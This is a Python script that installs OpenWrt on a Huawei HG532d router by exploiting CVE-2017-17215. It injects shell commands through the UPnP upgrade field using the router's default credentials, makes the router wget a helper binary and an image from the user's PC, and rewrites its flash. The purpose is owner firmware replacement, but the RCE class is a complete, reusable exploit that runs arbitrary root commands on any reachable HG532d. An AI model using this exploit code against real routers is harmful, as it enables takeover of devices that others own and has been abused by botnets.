#!/usr/bin/env python3
"""
One-command OpenWrt flashing for a stock Huawei HG532d over the network.

Exploits CVE-2017-17215 (UPnP command injection on TCP 37215) to run commands
as root, transfers a static MIPS `mtdflash` helper and the OpenWrt image via
Huawei's `/usr/bin/wget` client, flashes the image to flash offset 0x10000,
verifies it, reboots, and waits for OpenWrt SSH.

Requirements:
  - PC connected to a LAN port of the stock HG532d (router at 192.168.1.1)
  - `requests` Python package
  - final direct-mode image from tools/make_hg532d_hybrid.py
  - tools/mtdflash (MIPS big-endian static binary)
"""

import argparse
import html
import http.server
import os
import socket
import socketserver
import struct
import sys
import threading
import time
import zlib

import requests
from requests.auth import HTTPDigestAuth

DEFAULT_ROUTER = "192.168.1.1"
DEFAULT_LISTEN_PORT = 18082
DEFAULT_NEW_IP = "192.168.1.254"

FLASH_START = 0x10000
FLASH_CONFIG = 0x3F5000
MAX_IMAGE_SIZE = FLASH_CONFIG - FLASH_START     # 0x3e5000
NUM_ERASE_SIZE = 0x1000
UPNP_PATH = "/ctrlt/DeviceUpgrade_1"


def raw_crc32(data: bytes) -> int:
    return (~zlib.crc32(data)) & 0xFFFFFFFF


def validate_image(data: bytes) -> None:
    if len(data) < 0x200:
        raise ValueError("image is too small")
    if len(data) > MAX_IMAGE_SIZE:
        raise ValueError(
            f"image is {len(data):#x} bytes; max for flash 0x10000..0x3f5000 "
            f"is {MAX_IMAGE_SIZE:#x}"
        )
    tag = data[:0x200]
    stored = struct.unpack("<I", tag[0x1fc:0x200])[0]
    computed = raw_crc32(tag[:0x1fc])
    if stored != computed:
        raise ValueError(
            "image does not have a valid legacy CFE tag CRC at 0x1fc "
            f"(stored {stored:#010x}, computed {computed:#010x}). "
            "Use tools/make_hg532d_hybrid.py --mode direct."
        )
    if tag[0x38:0x3c] != struct.pack(">I", 2):
        raise ValueError("image legacy tag has unexpected system_type")
    if tag[0x10c:0x110] != struct.pack(">I", 0x44):
        raise ValueError("image legacy tag does not point to kernel at 0x11000")


class EventLog:
    def __init__(self) -> None:
        self._paths = []
        self._cv = threading.Condition()

    def mark(self) -> int:
        with self._cv:
            return len(self._paths)

    def record(self, path: str) -> None:
        with self._cv:
            self._paths.append(path)
            self._cv.notify_all()

    def seen_since(self, mark: int, path: str) -> bool:
        with self._cv:
            return path in self._paths[mark:]

    def wait_for_since(self, mark: int, pred, timeout: float):
        deadline = time.monotonic() + timeout
        with self._cv:
            while True:
                for p in self._paths[mark:]:
                    if pred(p):
                        return p
                left = deadline - time.monotonic()
                if left <= 0:
                    return None
                self._cv.wait(left)


class Server(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


def make_handler(payloads, log: EventLog):
    class Handler(http.server.BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.0"

        def do_GET(self) -> None:
            path = self.path.split("?", 1)[0]
            data = payloads.get(path)
            if data is not None:
                self.send_response(200)
                self.send_header("Content-Type", "application/octet-stream")
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                try:
                    self.wfile.write(data)
                    self.wfile.flush()
                except (BrokenPipeError, ConnectionResetError):
                    pass
                log.record(path)
                return
            body = b"OK"
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            try:
                self.wfile.write(body)
                self.wfile.flush()
            except (BrokenPipeError, ConnectionResetError):
                pass
            log.record(path)

        def log_message(self, fmt, *args) -> None:
            pass

    return Handler


def detect_listen_ip(router: str) -> str:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((router, 37215))
        return s.getsockname()[0]
    finally:
        s.close()


class RCE:
    def __init__(self, router: str, listen_ip: str, listen_port: int,
                 log: EventLog) -> None:
        self.router = router
        self.listen_ip = listen_ip
        self.listen_port = listen_port
        self.log = log
        self.upnp_url = f"http://{router}:37215{UPNP_PATH}"

    def _trigger(self, wrapped_cmd: str, timeout: float) -> None:
        url = f"http://{self.listen_ip}:{self.listen_port}/$({wrapped_cmd})"
        xml_url = html.escape(url, quote=False)
        body = (
            '<?xml version="1.0" ?>\n'
            '<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" '
            's:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">\n'
            '<s:Body><u:Upgrade xmlns:u="urn:schemas-upnp-org:service:WANPPPConnection:1">\n'
            f'<NewStatusURL>http://{self.listen_ip}:{self.listen_port}/status</NewStatusURL>\n'
            f'<NewDownloadURL>{xml_url}</NewDownloadURL>\n'
            '</u:Upgrade></s:Body></s:Envelope>'
        )

        def send() -> None:
            try:
                requests.post(
                    self.upnp_url,
                    data=body.encode(),
                    headers={"Content-Type": 'text/xml; charset="utf-8"'},
                    auth=HTTPDigestAuth("dslf-config", "admin"),
                    timeout=timeout,
                )
            except Exception:
                # The router may reset the connection while executing a
                # long-running command or rebooting; callbacks tell the truth.
                pass

        threading.Thread(target=send, daemon=True).start()

    def run_command(self, cmd: str, timeout: float = 45.0) -> None:
        mark = self.log.mark()
        wrapped = "{ " + cmd + " ; } >/dev/null 2>&1"
        self._trigger(wrapped, timeout=30)
        path = self.log.wait_for_since(mark, lambda p: p == "/", timeout)
        if path is None:
            raise RuntimeError(f"router did not acknowledge command: {cmd}")

    def run_upload(self, remote_path: str, served_path: str,
                   timeout: float = 90.0) -> None:
        mark = self.log.mark()
        cmd = (
            f"rm -f {remote_path}; /usr/bin/wget -g -P {self.listen_port} "
            f"-l {remote_path} -r {served_path} {self.listen_ip}"
        )
        self._trigger("{ " + cmd + " ; } >/dev/null 2>&1", timeout=30)
        ack = self.log.wait_for_since(mark, lambda p: p == "/", timeout)
        if ack is None:
            raise RuntimeError(f"router did not acknowledge upload of {served_path}")
        if not self.log.seen_since(mark, served_path):
            raise RuntimeError(
                f"router never fetched {served_path}; check --listen-ip"
            )

    def flash(self, flash_cmd: str, flash_timeout: float) -> None:
        mark = self.log.mark()
        wrapped = "{ " + flash_cmd + " ; } >/dev/null 2>&1"
        self._trigger(wrapped, timeout=5)
        path = self.log.wait_for_since(
            mark, lambda p: p in ("/FLASH_OK", "/FLASH_FAIL"), flash_timeout
        )
        if path is None:
            raise RuntimeError("timeout waiting for flash result callback")
        if path == "/FLASH_FAIL":
            raise RuntimeError("mtdflash reported FLASH_FAIL (verify failed)")
        print("[+] FLASH_OK received", flush=True)


def wait_tcp(host: str, port: int, timeout: float, source_ip: str = None) -> bool:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        try:
            kw = {}
            if source_ip:
                kw["source_address"] = (source_ip, 0)
            sock = socket.create_connection((host, port), timeout=2, **kw)
            sock.close()
            return True
        except OSError:
            time.sleep(2)
    return False


def main() -> int:
    here = os.path.dirname(os.path.abspath(__file__))
    ap = argparse.ArgumentParser(
        description="Flash OpenWrt to a stock Huawei HG532d via CVE-2017-17215 "
                    "and a static MIPS mtdflash helper."
    )
    ap.add_argument("--image", required=True,
                    help="direct-mode OpenWrt image from make_hg532d_hybrid.py")
    ap.add_argument("--router", default=DEFAULT_ROUTER,
                    help=f"stock HG532d IP (default {DEFAULT_ROUTER})")
    ap.add_argument("--listen-ip", default=None,
                    help="local IP reachable by the router (auto-detected if omitted)")
    ap.add_argument("--listen-port", type=int, default=DEFAULT_LISTEN_PORT)
    ap.add_argument("--mtdflash", default=os.path.join(here, "mtdflash"),
                    help="path to MIPS big-endian static mtdflash binary")
    ap.add_argument("--new-ip", default=DEFAULT_NEW_IP,
                    help=f"expected OpenWrt LAN IP after reboot (default {DEFAULT_NEW_IP})")
    ap.add_argument("--flash-timeout", type=float, default=360.0,
                    help="seconds to wait for mtdflash FLASH_OK/FLASH_FAIL")
    ap.add_argument("--boot-timeout", type=float, default=360.0,
                    help="seconds to wait for OpenWrt SSH after flashing")
    ap.add_argument("--dry-run", action="store_true",
                    help="validate inputs and print plan without touching the router")
    args = ap.parse_args()

    image = open(args.image, "rb").read()
    validate_image(image)
    mtdflash = open(args.mtdflash, "rb").read()
    if mtdflash[:4] != b"\x7fELF":
        raise SystemExit(f"{args.mtdflash} is not an ELF binary")

    # Pad with 0xff up to the config partition. mtdflash erases/writes the whole
    # region, leaving rootfs_data (0x3df000..0x3f5000) clean for first-boot JFFS2.
    padded = image.ljust(MAX_IMAGE_SIZE, b"\xff")

    listen_ip = args.listen_ip or detect_listen_ip(args.router)
    print(f"[*] router       : {args.router}")
    print(f"[*] listen       : {listen_ip}:{args.listen_port}")
    print(f"[*] image        : {len(image)} bytes (+{len(padded) - len(image)} padding)")
    print(f"[*] flash region : {FLASH_START:#x}..{FLASH_CONFIG:#x}")
    print(f"[*] expected IP  : {args.new_ip} (SSH port 22 after reboot)")

    if args.dry_run:
        print("[+] dry-run validation OK; not contacting router")
        return 0

    log = EventLog()
    payloads = {"/mtdflash": mtdflash, "/openwrt.bin": padded}
    srv = Server(("0.0.0.0", args.listen_port), make_handler(payloads, log))
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    rce = RCE(args.router, listen_ip, args.listen_port, log)

    try:
        print("[*] uploading mtdflash via UPnP RCE + Huawei wget", flush=True)
        rce.run_upload("/tmp/mtdflash", "/mtdflash", timeout=30)
        print("[*] uploading OpenWrt image", flush=True)
        rce.run_upload("/tmp/openwrt.bin", "/openwrt.bin", timeout=90)
        print("[*] making mtdflash executable", flush=True)
        rce.run_command("chmod 755 /tmp/mtdflash", timeout=20)

        flash_cmd = (
            f"/tmp/mtdflash /dev/mtd1 {FLASH_START:#x} /tmp/openwrt.bin "
            f"{NUM_ERASE_SIZE:#x} verify {listen_ip} {args.listen_port} reboot"
        )
        print(f"[*] flashing: {flash_cmd}", flush=True)
        rce.flash(flash_cmd, args.flash_timeout)
    finally:
        srv.shutdown()
        srv.server_close()

    print("[*] waiting for OpenWrt SSH", flush=True)
    if wait_tcp(args.new_ip, 22, args.boot_timeout, source_ip=listen_ip):
        print(f"[+] OpenWrt is up at {args.new_ip}")
        print(f"[+] try: ssh root@{args.new_ip}")
        return 0
    print(f"[-] SSH port 22 on {args.new_ip} did not open within "
          f"{args.boot_timeout:.0f}s (first boot can be slow)", file=sys.stderr)
    return 1


if __name__ == "__main__":
    sys.exit(main())
